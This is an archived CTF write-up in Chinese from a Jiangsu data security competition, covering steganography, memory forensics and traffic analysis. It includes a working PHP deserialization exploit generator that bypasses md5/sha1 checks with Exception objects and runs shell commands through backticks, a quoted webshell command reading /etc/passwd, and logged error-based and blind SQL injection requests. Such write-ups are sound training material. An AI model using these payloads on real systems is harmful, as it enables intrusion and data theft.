---
title: 江苏省第二届数据安全技术应用职业技能竞赛wp及复现 n0o0b
author: n0o0b
blog_name: n0o0b's blog - 程序可以逆向，人生可以吗
blog_url: https://www.n0o0b.com/
source_url: https://www.n0o0b.com/archives/6cdce096-92bd-400a-8871-ff34e1390a93
published_at: '2027-01-02'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- CTF
- writeup
summary: 02 数据安全解题赛 1、ds0602(30分)： 题目描述：分析程序，获取对应附件中加密文件的原始数据，正确答案请&#
license: 版权归原作者所有
content_hash: sha256:724ade3e0575c3eb89c3c7cbd5483fb6b659c07e60de9741ef8ef2bae231f9e8
---

> **原文标题**：江苏省第二届数据安全技术应用职业技能竞赛wp及复现 n0o0b
> **作者 / 博客**：n0o0b（[n0o0b's blog - 程序可以逆向，人生可以吗](https://www.n0o0b.com/)）
> **原文链接**：<https://www.n0o0b.com/archives/6cdce096-92bd-400a-8871-ff34e1390a93>
> **发布日期**：2027-01-02 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 02 数据安全解题赛

### 1、ds0602(30分)：

> 题目描述：分析程序，获取对应附件中加密文件的原始数据，正确答案请提交解密后数据的第6行第2列数据

![image-20240803203111540](https://oss.n0o0b.com/img/202408032031674.png)

赛博厨一把梭

flag：767378199223105126

### 2、333file(45分):

> 题目描述：请下载并分析文件，获取重要数据

audacity打开发现没什么东西

binwalk一下发现有zip信息

![image-20240804163325451](https://oss.n0o0b.com/img/202408041633506.png)

再foremost一下分离出另一段音频

![image-20240804163328795](https://oss.n0o0b.com/img/202408041633828.png)

audacity打开发现频谱图是一段密码pass:stego0626

![image-20240804163546926](https://oss.n0o0b.com/img/202408041635021.png)

010打开，找到`0x339CDE`偏移处，发现数据区少个头([关于zip](https://www.n0o0b.com/archives/328776d0-d89c-4426-81ec-730c7f2544ba))

![image-20240804165211551](https://oss.n0o0b.com/img/202408041652598.png)

补上数据区的PK头，即`504B0304`

![image-20240804170527810](https://oss.n0o0b.com/img/202408041705860.png)

打开zip，发现需要密码，输入刚才找到的`stego0626`，打开发现乱码

![image-20240804170628260](https://oss.n0o0b.com/img/202408041706301.png)

是zlib压缩数据

![image-20240804172243342](https://oss.n0o0b.com/img/202408041722387.png)

丢赛博厨里

![image-20240804172348112](https://oss.n0o0b.com/img/202408041723182.png)

flag：81633464866e622d275c309b22cb907b

### 3、pf文件分析(35分)：

> 题目描述：某公司某天通过监测发现有一个员工最近正在窃取公司的机密信息，从他的电脑获取了一个压缩文件包，里面有软件运行的统计信息。想要知道他是怎么干的，首先需要找到他最常用的软件，然后开始调查。
> 答案为使用次数最多的软件名称，例如软件名是IEXPLORE.EXE，则答案是IEXPLORE.EXE,所有字母请大写

压缩包名`SUFNUEFTU1dPUkQ=`base64解密即为密码

![image-20240803211356207](https://oss.n0o0b.com/img/202408032113260.png)

发现`prefetch`文件夹，里面都是`.pd`文件

使用`WinPrefetchView`，更改prefetch

![image-20240803211547251](https://oss.n0o0b.com/img/202408032115288.png)

运行次数降序排列

![image-20240803211833299](https://oss.n0o0b.com/img/202408032118458.png)

发现`SEARCHFILTERHOST.EXE`运行次数最多

flag：SEARCHFILTERHOST.EXE

### 4、丢失的资料(45分)：

> 题目描述：销售小张为了保护自己的客户资源，将一个重要客户的资料进行了重重保护，但他最近却发现自己忘记了关键的密码信息。请分析文件，帮助小张找回该资料，将资料中客户的手机号的32位小写md5值就是答案。题目附件请访问： [https://www.123pan.com/s/44wjVv-516Wd.html?提取码：LjL0](https://www.123pan.com/s/44wjVv-516Wd.html?%E6%8F%90%E5%8F%96%E7%A0%81%EF%BC%9ALjL0)

执行

```cmd
 Volatility -f 1.raw --profile=Win7SP1x64 pslist
```

发现

![image-20240805021310922](https://oss.n0o0b.com/img/202408050213960.png)

获取TrueCrypt主密钥信息，并保存

```cmd
 Volatility -f 1.raw --profile=Win7SP1x64 truecryptmaster -D .
```

![image-20240805023044388](https://oss.n0o0b.com/img/202408050230438.png)

使用[MKDecrypt](https://github.com/fjh1997/MKDecrypt)恢复并挂载disk文件

```sh
python3 MKDecrypt.py disk  -X ./0xfffffa80031c71a8_master.key
```

![image-20240805032552676](https://oss.n0o0b.com/img/202408050325738.png)

> 脚本必须在linux上运行，wsl不方便挂载，wm优选

从挂载的disk中找到`客户信息表.xls`，有密码

![image-20240805032619693](https://oss.n0o0b.com/img/202408050326742.png)

执行

```cmd
Volatility -f 1.raw --profile=Win7SP1x64 cmdscan
```

![image-20240805033016226](https://oss.n0o0b.com/img/202408050330288.png)

发现mysql密码`ImportantInfo`

发现`ImportantInfo`就是xls密码

![image-20240805033717931](https://oss.n0o0b.com/img/202408050337974.png)

md5加密

![image-20240805033800127](https://oss.n0o0b.com/img/202408050338182.png)

flag：6a9902ce8b8cc3cc24db1bafc19e0d65

### 5、greatphp(45分):

> <http://139.224.191.215:32813>
>
> 题目描述：分析代码，获取重要数据

```php
<?php
error_reporting(0);
class WOSHIMALOU {
    public $Nihao;
    public $Wohao;

    public function __wakeup(){
        if( ($this->Nihao != $this->Wohao) && (md5($this->Nihao) === md5($this->Wohao)) && (sha1($this->Nihao)=== sha1($this->Wohao)) ){
           if(!preg_match("/\<\?php|\(|\)|\"|\'/", $this->Nihao, $match)){
               eval($this->Nihao);
           } else {
               die("Try!!!!!!!!!");
           }

        }
    }
}

if (isset($_GET['getflag'])){
    unserialize($_GET['getflag']);
} else {
    highlight_file(__FILE__);
}
```

对于此题可以利用php原生类**Exception**或**Error**或**ErrorException**绕过

例如**Exception**

```php
class Exception implements Throwable {
	/* 属性 */
	protected string $message = "";
	private string $string = "";
	protected int $code;
	protected string $file = "";
	protected int $line;
	private array $trace = [];
	private ?Throwable $previous = null;
	/* 方法 */
	public __construct(string $message = "", int $code = 0, ?Throwable $previous = null)
	final public getMessage(): string
	final public getPrevious(): ?Throwable
    final public getCode(): int
    final public getFile(): string
    final public getLine(): int
    final public getTrace(): array
    final public getTraceAsString(): string
    public __toString(): string
	private __clone(): void
}
```

> *message*
>
> 异常消息内容
>
> *code*
>
> 异常代码
>
> *file*
>
> 抛出异常的文件名
>
> *line*
>
> 抛出异常在该文件中的行号
>
> *previous*
>
> 之前抛出的异常
>
> *string*
>
> 字符串形式的堆栈跟踪
>
> *trace*
>
> 数组形式的堆栈跟踪

那么**Exception**到底有什么用呢

![image-20240804232742942](https://oss.n0o0b.com/img/202408042327990.png)

以上输出了

```output
Exception: here is massage! in D:\Users\1\Downloads\a.php:3
Stack trace:
#0 {main}
```

当**Exception**被当做string使用时，会自动调用**Exception**下的`__tostring`方法，然后返回`$string`私密属性

两次`print_r`函数可以发现`string:Exception:private`属性是在调用`__tostring`方法时生成的

![image-20240804233549814](https://oss.n0o0b.com/img/202408042335908.png)

![image-20240805001901522](https://oss.n0o0b.com/img/202408050019596.png)

> 相当于，md5是对于以下字符串作运算
>
> ```str
> Exception: here is massage! in D:\Users\1\Downloads\a.php:3
> Stack trace:
> #0 {main}
> ```

于是，可以轻易绕过`md5`和`sha1`，对Exception实例对象作MD5或sha1运算会返回`__tostring`方法的返回值，即`$string`属性，而对于`$string`属性，是由`$message`属性加上`$line`属性文件位置以及固定字符串合成的，除了`$message`属性和`$line`属性其他都是基本不变的，所以Exception实例对象MD5或sha1运算的返回仅仅与`$message`属性和`$line`属性有关，即第一个参数和行号有关

在实例化代码同行的前提下，对于两个参数完全相等的`Exception`实例对象是弱等于但不强等于的

![image-20240805000510159](https://oss.n0o0b.com/img/202408050005219.png)

![image-20240805000832399](https://oss.n0o0b.com/img/202408050008483.png)

于是，若想绕过`($this->Nihao != $this->Wohao) && (md5($this->Nihao) === md5($this->Wohao)) && (sha1($this->Nihao)=== sha1($this->Wohao))`，首先需要赋于`$Nihao`和`$Wohao`二者**Exception**实例对象，然后即可转化为`$Nihao`和`$Wohao`对象之间弱不等于且`__tostring`返回值强等于，剩下必须保证`Exception`实例的第一个参数相同，二者实例化同行，且控制与`__tostring`返回值不相干的属性不相同即可

以下利用第二个参数异常代码`$code`绕过，可以发现行数都为15，异常代码一个为1，一个为0，异常消息内容都为<shell>

![image-20240805010932152](https://oss.n0o0b.com/img/202408050109224.png)

![image-20240805011001728](https://oss.n0o0b.com/img/202408050110815.png)

绕过可以轻松实现，可如何执行eval函数内php代码呢呢？

同样的，eval函数也将参数视为字符串类型，由此，传入Exception实例对象也会调用魔法函数__tostring，最后

测试发现，对于Exception实例对象的字符串返回中异常消息内容的前部分，即`Exception:`，php不对其解析，不会构成报错

![image-20240805011913171](https://oss.n0o0b.com/img/202408050119229.png)

> `:`前可存在任意连续字符

而异常消息体后的内容可以通过`?>`闭合绕过，同时多余内容不做php解析直接输出

![image-20240805013417118](https://oss.n0o0b.com/img/202408050134201.png)

`/\<\?php|\(|\)|\"|\'/`正则，括号引号都被过滤了，如何执行shell呢，四大命令执行函数都用不了了，那就反引号简单绕过

![image-20240805013916685](https://oss.n0o0b.com/img/202408050139763.png)

最终payload生成脚本如下

```php
<?php
class WOSHIMALOU
{
    public $Nihao;
    public $Wohao;
    public function __construct($a, $b){
        $this->Nihao=$a;
        $this->Wohao=$b;
    }
}
$shell="echo `shell`;?>";	//填入shell命令
$a = new Exception($shell);$b = new Exception($shell,1);
$o = new WOSHIMALOU($a,$b);
$s = urlencode(serialize($o));
echo $s;
```

## 04 数据安全分析赛

### 简单分析

#### 1、请填写正确答案

> 小明所创建的网站受到了攻击，现在需要对数据包进行分析，请你帮助他解答疑惑问题一：攻击者成功登陆后台的账号密码是？（如账号为admin，密码为admin，提交admin:admin

分析http流

在流9中，发现登录痕迹

![image-20240803204358524](https://oss.n0o0b.com/img/202408032043603.png)

发现前几次账号密码错误

![image-20240803203920881](https://oss.n0o0b.com/img/202408032039924.png)

最后一次正确

![image-20240803204432029](https://oss.n0o0b.com/img/202408032044064.png)

其请求信息如下

```post
POST /includes/login.php HTTP/1.1
Host: 172.16.5.217
Connection: keep-alive
Content-Length: 50
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Origin: http://172.16.5.217
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://172.16.5.217/index.php?l=x
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: PHPSESSID=a61k2c2kpq11runk1jmkq0q731

user_uname=elvis&user_pass=1234&loginsubmit=Log+In
```

flag：elvis:1234

#### 2、请填写正确答案（问答）

> 问题二：攻击者使用的webshell文件名称以及执行了什么命令？
> （如文件名称为123.php，命令为ls，则提交123.php:ls）

导出http对象发现`webshe11here.php`文件

![image-20240803204850093](https://oss.n0o0b.com/img/202408032048152.png)

对`webshe11here.php`post上传了shell

```
cmd=system%28%27cat+..%2F..%2F..%2F..%2Fetc%2Fpasswd%27%29%3
```

![image-20240803205105040](https://oss.n0o0b.com/img/202408032051142.png)

url解码

![image-20240803205402126](https://oss.n0o0b.com/img/202408032054193.png)

执行`cat ../../../../etc/passwd`

webshe11here.php:cat …/…/…/…/etc/passwd

#### 3、请填写正确答案（问答问题三）：

> 被登录的后台用户对应的邮箱是什么？(如[[email protected]](/cdn-cgi/l/email-protection)）

[第一问](#1%E3%80%81%E8%AF%B7%E5%A1%AB%E5%86%99%E6%AD%A3%E7%A1%AE%E7%AD%94%E6%A1%88)得到登录用户为`elvis`

通过报错注入拿到`uname`、`user_date`、`user_email`、`user_pass`等

```get
GET /post.php?pid=111%20AND%20GTID_SUBSET%28CONCAT%280x71766b7871%2C%28SELECT%20MID%28%28IFNULL%28CAST%28user_uname%20AS%20NCHAR%29%2C0x20%29%29%2C1%2C190%29%20FROM%20ed01cms.cms_users%20ORDER%20BY%20user_id%20LIMIT%200%2C1%29%2C0x716a7a7071%29%2C4061%29 HTTP/1.1
```

找到流99处(tcp.stream eq 99)，爆出user_id=1处，`uname`为`elvis`

![image-20240804153317268](https://oss.n0o0b.com/img/202408041533417.png)

通过限制user_id=1，找到其对应邮箱在流90

![image-20240804160025988](https://oss.n0o0b.com/img/202408041600051.png)

![image-20240804160240290](https://oss.n0o0b.com/img/202408041602337.png)

flag：[[email protected]](/cdn-cgi/l/email-protection)

### 黑客攻击探秘

#### 1、请填写正确答案(问答)

> 某应用程序被攻击了，请分析日志回答以下问题
> 问题一：请问黑客采取的攻击手段是？（如有英文字母请大写）答案请先base64编码
> 后提交。例如：黑客采取的攻击手段是暴力破解，则先对“暴力破解”四个字进行 base64编码，得到5pq05Yqb56c06Kei，则提交5pq05Yqb56c06Kej

显然SQL注入，而且是盲注

![image-20240803210005682](https://oss.n0o0b.com/img/202408032100783.png)

对`SQL注入`base64加密

flag：U1FM5rOo5YWl

#### 2、请填写正确答案(问答)

> 问题二：请问黑客最终破解的数据库名、表名以及字段名是什么？请用下划线连接
> 例如：Database_table_column 输入答案

```log
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'%C2%80',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 454 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'%7F',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 450 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'~',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 450 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'%7D',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 450 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'%7C',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 450 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'%7B',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 450 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'z',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 449 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'y',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 449 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'x',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 449 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'w',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'v',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 449 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'u',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20't',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20's',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'r',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'q',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 449 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'p',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 449 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'o',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'n',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'm',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'l',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'k',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 449 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'j',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 449 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'i',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'h',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'g',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),1,1)%20=%20'f',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 501 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'%C2%80',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 453 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'%7F',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 450 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'~',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 450 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'%7D',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 450 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'%7C',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 450 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'%7B',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 450 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'z',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 449 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'y',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 449 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'x',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 449 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'w',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'v',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 449 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'u',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20't',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20's',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'r',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'q',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'p',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'o',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'n',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'm',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 448 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),2,1)%20=%20'l',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 506 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),3,1)%20=%20'%C2%80',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 453 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),3,1)%20=%20'%7F',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 450 "-" "python-requests/2.26.0"
172.17.0.1 - - [30/Jun/2024:01:44:01 +0000] "GET /index.php?id=1%20and%20if(substr((select%20column_name%20from%20information_schema.columns%20where%20table_name='flag'%20and%20table_schema='sqli'),3,1)%20=%20'~',1,(select%20table_name%20from%20information_schema.tables)) HTTP/1.1" 200 450 "-" "python-requests/2.26.0"
